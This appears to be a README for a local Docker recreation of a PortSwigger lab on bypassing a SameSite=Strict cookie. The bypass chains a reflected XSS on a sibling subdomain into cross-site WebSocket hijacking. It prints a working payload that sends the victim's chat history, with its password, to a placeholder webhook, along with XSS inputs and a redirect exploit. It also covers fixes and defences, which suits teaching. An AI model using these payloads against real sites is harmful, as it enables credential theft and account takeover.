# Lab: SameSite Strict bypass via sibling domain

> **PortSwigger Web Security Academy — PRACTITIONER** · white-box reimplementation (Python/aiohttp + Docker)
>
> **Original lab ID format:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Objective:** log in to the **victim's account** by performing a cross-site WebSocket hijacking (CSWSH) attack that exfiltrates the victim's chat history — the history contains the victim's credentials in plain text.
> **Prerequisite:** understand [WebSocket vulnerabilities](https://portswigger.net/web-security/websockets).

A hands-on, white-box recreation: instead of black-box clicking, you read the exact source that makes this lab solvable, trace the data flow across **two hosts in the same site**, chain a reflected XSS into a CSWSH, and reproduce the official solution against your own containers.

---

## 1. TL;DR — run it

```bash
docker compose up --build
```

Because SameSite is defined by *site* (scheme + registrable domain), this lab needs **two hosts that share a registrable domain** plus **one cross-site host**. The lab uses the public wildcard DNS **`lvh.me`** (resolves `*.lvh.me` → `127.0.0.1`), so no `hosts`-file editing is needed:

| Service | URL | What it runs |
|---|---|---|
| `lab` (main + cms) | http://academy.lvh.me:3100 · http://cms-academy.lvh.me:3100 | **Vulnerable** server (`server.py`) — attack these |
| `lab-secure` (main + cms) | http://academy.lvh.me:3101 · http://cms-academy.lvh.me:3101 | **Fixed** server (`secure_server.py`) — compare |
| `exploit-server` | http://localhost:8890 | Attacker infra: exploit editor + `/exploit`. Exfil goes to **your external webhook** (paste the URL in the editor) or the built-in `/logs` |

No Docker? `pip install -r requirements.txt`, then `python server.py` (Node-style; Python ≥ 3.11).

```bash
# Rebuild after editing code
docker compose up --build -d
# The victim's password is generated at startup. Fix it for reproducible tests:
VICTIM_PASSWORD=test123 docker compose up --build
```

> **Two hosts, one port, one process.** `academy.lvh.me` and `cms-academy.lvh.me` share the registrable domain **`lvh.me`**, so they are the **same site**. The server routes them by the `Host` header (`is_cms_host()` in `lab_common.py`). `localhost:8890` is a *different* host/site — it models the PortSwigger exploit server.
>
> **Always use the canonical hostnames.** The server redirects any non-`*.lvh.me` host (e.g. `localhost:3100`) to `academy.lvh.me` — otherwise the exploit server at `localhost:8890` would suddenly be the *same site* as the main app and the SameSite lesson would silently collapse.
>
> **Port busy?** The host ports are configurable: `LAB_HTTP_PORT`, `LAB_SECURE_PORT`, `EXPLOIT_PORT` (defaults `3100`/`3101`/`8890`). E.g.
> `LAB_HTTP_PORT=3200 LAB_SECURE_PORT=3201 EXPLOIT_PORT=8891 docker compose up -d` and browse `academy.lvh.me:3200`.

---

## 2. The challenge

The app has a **live chat** feature whose WebSocket handshake carries **no unpredictable token** (no CSRF/CSWSH protection), and whose session cookie is **`SameSite=Strict`**. Strict cookies are never sent on **cross-site** requests — so a CSWSH from a hostile origin gets a brand-new anonymous session with an empty history, which is useless.

But there is a second host in the **same site**: `cms-academy.lvh.me` has a **reflected XSS**. Because "same site" is decided by the *registrable domain*, a script running on the sibling host is still **same-site** — so the Strict cookie **is** sent on the WebSocket handshake it opens. The XSS becomes the launchpad that bypasses SameSite.

The victim (`carlos`) has already chatted with support and pasted his password into the transcript. You must:

1. Find the sibling domain (a leaked CORS header gives it away).
2. Use its reflected XSS to open a same-site WebSocket to `/chat` in a session that holds the victim's cookie.
3. Exfiltrate the victim's chat history → recover `carlos`'s password.
4. Log in as `carlos`.

---

## 3. Step-by-step solution (mirrors the official one, on local hosts)

### Step 1 — study the live chat

Open **http://academy.lvh.me:3100/chat** and send a couple of messages (the chat client is the *real* academy `chat.js`, served at `/resources/js/chat.js` — it opens the WebSocket, sends `READY`, renders frames, sends typed messages). In Burp (or DevTools) look at the WebSocket handshake — it's a plain `GET /chat` with **no token**. Refresh the page and watch the client send **`READY`**, which makes the server return the whole chat history.

![Step 1 - the live chat page](evidence/step-1-chat.png)

### Step 2 — confirm the CSWSH and see SameSite block the cross-site version

The CSWSH proof of concept (open the exploit server editor at **http://localhost:8890**, click **View exploit**). Point the `fetch` target at **your external webhook tool** (webhook.site / Pipedream / Burp Collaborator `oastify.com`) — no config needed, just paste your URL into the **"Exfil target"** box on the editor page (or edit the script directly in the textarea):

```html
<script>
    var ws = new WebSocket('ws://academy.lvh.me:3100/chat');
    ws.onopen = function() { ws.send("READY"); };
    ws.onmessage = function(event) {
        fetch('https://YOUR-WEBHOOK-TOKEN.webhook.site', {method: 'POST', mode: 'no-cors', body: event.data});
    };
</script>
```

> Don't want to touch any webhook? Then do nothing at all: the payload defaults to the exploit server's built-in collector and you poll **http://localhost:8890/logs**.

First, plant the victim's session (stand-in for the real victim browser — see §10):

**http://academy.lvh.me:3100/simulate-victim** → sets the victim's `SameSite=Strict` cookie for `academy.lvh.me`.

Now load the exploit. It opens a WS from the **cross-site** origin `localhost:8890`, so the Strict cookie is **dropped** → the server creates a brand-new anonymous session. Poll your webhook: you get only the `CONNECTED` frame — **no credentials**. This is SameSite doing its job.

![Step 2 - the exploit server editor (cross-site origin)](evidence/step-2-exploit-server.png)

> Inspect the handshake in Burp: the **session cookie is missing** on the request coming from `localhost:8890`, exactly as the official lab describes for the exploit-server attempt.

### Step 3 — find the sibling domain

Responses to **script / image / css** requests carry a CORS header that leaks the sibling host:

```
GET /resources/css/labs.css  →  Access-Control-Allow-Origin: http://cms-academy.lvh.me:3100
```

### Step 4 — confirm the reflected XSS on the CMS

Visit **http://cms-academy.lvh.me:3100/login**, submit any username, and see it reflected raw in *"Invalid username: …"*. It has **no CSRF token** and works on **GET** too (Burp: *Change request method*). Inject:

```
GET /login?username=<script>alert(1)</script>&password=x
```

→ `alert(1)` fires. This is the same-site XSS primitive.

![Step 4 - the CMS reflects the username raw (XSS)](evidence/step-3-cms-xss.png)

The reflection, as seen by the server ([raw evidence](evidence/raw-cms-xss.txt)):

### Step 5 — bypass SameSite: CSWSH launched from the sibling

URL-encode the CSWSH script from Step 2, then trigger the CMS XSS with it as the `username` parameter — either directly in the address bar, or (faithfully) wrapped in an exploit-server page:

```html
<script>
    document.location = "http://cms-academy.lvh.me:3100/login?username=<URL-ENCODED-CSWSH-SCRIPT>&password=x";
</script>
```

Because the navigation lands on `cms-academy.lvh.me` (a **same-site** host), the WebSocket it opens to `ws://academy.lvh.me:3100/chat` **includes the victim's Strict cookie**. `READY` now returns the **victim's chat history**, including the frame:

```json
{"user": "You", "content": "No problem, my password is <PASSWORD>"}
```

### Step 6 — recover the credentials and log in

Poll your **external webhook** and copy the password. Go to **http://academy.lvh.me:3100/login**, submit `carlos` + the stolen password (with the CSRF token from the form), and the green **"Congratulations, you solved the lab!"** banner appears.

![Step 6 - logged in as carlos, solved banner](evidence/step-4-solved.png)

---

## 4. White-box: what the vulnerable code actually looks like

Everything is in [`lab_common.py`](lab_common.py). The two things that make the chain possible:

**① The reflected XSS on the CMS** (`cms_login`, `secure=False`):

```python
elif username and password:
    reflected = escape_html(username) if secure else username   # ← RAW when vulnerable
    error = "Invalid username: " + reflected
```

The username is interpolated into `<p>Invalid username: {username}</p>` with **no output encoding** — the XSS sink.

**② The session cookie is `SameSite=Strict`** (`attach_session_cookie`):

```python
resp.set_cookie("session", sid, httponly=True, samesite="Strict", max_age=3600)
```

**③ The WS handshake has no token** (`chat_ws`) — it authenticates purely by the session cookie, so whoever can make the victim's browser open a same-site WS can read the history via `READY`.

**Data flow of the attack:**

```
attacker (localhost:8890, CROSS-SITE)
   │  document.location = cms-academy.lvh.me:3100/login?username=<CSWSH>&password=x
   ▼
cms /login  →  <p>Invalid username: <script>…ws to academy…</script></p>   (XSS runs)
   │   (browser still holds victim cookie for academy.lvh.me)
   ▼
new WebSocket('ws://academy.lvh.me:3100/chat')
   │   same-site ⇒ SameSite=Strict cookie ATTACHED   ← the bypass
   ▼
ws.send("READY")
   ▼
server streams victim chat history (incl. password)
   ▼
onmessage → fetch('https://YOUR-WEBHOOK.webhook.site', {mode:'no-cors', body: event.data})
   ▼
external webhook (Collaborator) → password → login as carlos → solved
```

Why the *cross-site* attempt fails: from `localhost:8890`, the WS handshake to `academy.lvh.me` is **cross-site** → the Strict cookie is **not** attached → the server creates an **anonymous guest session** with an empty history.

---

## 5. SameSite deep-dive (the concepts behind the lab)

1. **Site ≠ Origin.** An *origin* is `scheme + host + port`. A *site* (for SameSite) is `scheme + registrable domain` (eTLD+1). Ports are ignored. `academy.lvh.me` and `cms-academy.lvh.me` are different *origins* but the **same site**.
2. **`SameSite=Strict`** sends the cookie on **same-site** requests only — never cross-site. It is the strongest SameSite setting, and yet it is **useless** if an attacker can already run script on *any same-site host*.
3. **SameSite is a "safe harbour", not an identity boundary.** Anything you trust as "same site" (a sibling subdomain, a CDN, a staging host) is effectively part of the trusted surface. One XSS anywhere in the site defeats SameSite for the whole site.
4. **WebSockets + cookies = CSWSH.** A WS handshake is just a subresource request with cookies. No CSRF-style token in the handshake + cookies attached = cross-site WebSocket hijacking.
5. **Schemeful same-site:** `http` and `https` versions of the same host are *cross-site*. Our lab uses `http` throughout so scheme doesn't interfere with the demonstration.

---

## 6. Verification without a browser

```bash
# 1) Session cookie is SameSite=Strict
curl -sI 'http://academy.lvh.me:3100/' | grep -i set-cookie
# session=…; HttpOnly; Path=/; SameSite=Strict

# 2) The sibling domain is leaked via CORS on a static resource
curl -sI 'http://academy.lvh.me:3100/resources/css/labs.css' | grep -i access-control
# Access-Control-Allow-Origin: http://cms-academy.lvh.me:3100

# 3) The CMS reflects the username RAW (XSS)
curl -s 'http://cms-academy.lvh.me:3100/login?username=%3Cscript%3Ealert(1)%3C%2Fscript%3E&password=x'
# <p>Invalid username: <script>alert(1)</script></p>

# 4) Main /login is CSRF-protected (faithful to the real lab)
curl -s -X POST -d 'username=x&password=y' 'http://academy.lvh.me:3100/login'
# "Missing parameter 'csrf'"
```

The WebSocket steps need a WebSocket client. A quick Python check that a **same-site** WS with the victim cookie returns the credentials, while a **no-cookie (cross-site)** WS returns only `CONNECTED`:

```python
# pip install aiohttp
import asyncio
from aiohttp import ClientSession, WSMsgType

async def probe(cookie):
    hdrs = {"Host": "academy.lvh.me:3100", "Origin": "http://cms-academy.lvh.me:3100"}
    if cookie: hdrs["Cookie"] = cookie
    async with ClientSession() as s:
        async with s.ws_connect("ws://127.0.0.1:3100/chat", headers=hdrs) as ws:
            await ws.send_str("READY")
            out = []
            try:
                while True:
                    m = await asyncio.wait_for(ws.receive(), 2)
                    if m.type == WSMsgType.TEXT: out.append(m.data)
                    else: break
            except asyncio.TimeoutError: pass
            return out

async def main():
    same = await probe("session=victim-academy")   # same-site: cookie attached
    cross = await probe(None)                       # cross-site: cookie dropped
    print("same-site  →", same)                     # includes the password frame
    print("cross-site →", cross)                    # only the CONNECTED frame

asyncio.run(main())
```

---

## 7. The fixes ([`secure_server.py`](secure_server.py))

The single root cause that enables the bypass is the **reflected XSS on the same-site sibling**. The secure build applies exactly one fix, mapped onto the vulnerable line:

```python
reflected = escape_html(username) if secure else username   # ← now ALWAYS encoded
```

Observably:

| Attack input | Vulnerable (3000) | Fixed (3001) |
|---|---|---|
| `?username=<script>alert(1)</script>&password=x` on CMS | reflected raw, **XSS fires** | reflected as `&lt;script&gt;…&lt;/script&gt;`, inert |
| CSWSH from `localhost:8890` | no cookie → empty history | no cookie → empty history (unchanged) |
| CSWSH from sibling XSS | **cookie attached → victim history leaks** | no XSS to launch it → **no leak** |

Production-grade defence in depth for this class of bug goes further:

- **Fix the XSS everywhere** (output-encode all user input) — the primary fix.
- **Don't put untrusted apps on the same registrable domain** as your auth-bearing app. A CMS should be a separate *site* (or use a separate cookie domain / `__Host-` cookie scoped to one subdomain).
- **Add a CSRF-style token to the WebSocket handshake** (and validate an `Origin` header) to stop CSWSH regardless of SameSite.
- Prefer `SameSite=Lax` as a pragmatic default, but understand it is still bypassable by same-site subdomains — it is *not* a substitute for fixing XSS.

---

## 8. Learning checklist

- [ ] Explain the difference between an *origin* and a *site*, and why the two hosts are the same site.
- [ ] Explain why `SameSite=Strict` is useless when any same-site host has XSS.
- [ ] Explain why a CSWSH from a cross-site origin gets an empty history (no cookie → new anonymous session).
- [ ] Explain why the same CSWSH from the sibling domain gets the victim's full history.
- [ ] Explain how the `Access-Control-Allow-Origin` header leaks the sibling domain.
- [ ] Reproduce the full chain against `academy.lvh.me:3100` and read the password from your external webhook.

---

## 9. Honesty notes

- **`/simulate-victim` is a helper, not a vulnerability.** In the real lab the victim is a *separate browser* (the PortSwigger bot) that holds the victim's cookie. A local single-browser lab can't run a second browser, so this endpoint plants the victim's `SameSite=Strict` session cookie in **your** browser to stand in for the victim's. The educational content — *watching the cookie be attached on same-site and dropped on cross-site requests* — is fully preserved.
- **Solving still requires the stolen password.** Merely holding the victim's session cookie does **not** solve the lab; the server only marks it solved when you submit `carlos` + the password (recovered from the exfiltration) at the main `/login`.
- **`lvh.me` / `localhost` need internet DNS.** `lvh.me` is a public wildcard DNS (→ `127.0.0.1`); if you are offline, add `academy.lvh.me` and `cms-academy.lvh.me` → `127.0.0.1` to your `hosts` file instead.

---

## 10. Reproducing the official flow end-to-end (quick map)

> **No configuration required.** Run `docker compose up` as-is. To use an
> external webhook, just paste your URL into the **"Exfil target"** box on the
> exploit editor (http://localhost:8890). To use the built-in collector,
> change nothing and poll http://localhost:8890/logs.

```
1. http://academy.lvh.me:3100/simulate-victim        → plant victim Strict cookie
2. http://localhost:8890/exploit                     → cross-site CSWSH → empty history (SameSite blocks)
3. GET /resources/css/labs.css on main               → ACAO leaks cms-academy.lvh.me
4. cms /login?username=<script>alert(1)</script>...  → XSS confirmed
5. cms /login?username=<URL-ENCODED-CSWSH>&password=x → same-site CSWSH → victim history + password
6. poll YOUR-WEBHOOK (or /logs)                      → read password
7. http://academy.lvh.me:3100/login  (carlos + password) → solved banner
```

---

*White-box reimplementation for the [PortSwigger Labs write-ups collection](../../../README.md). Source: PortSwigger Web Security Academy — [SameSite Strict bypass via sibling domain](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-sibling-domain).*
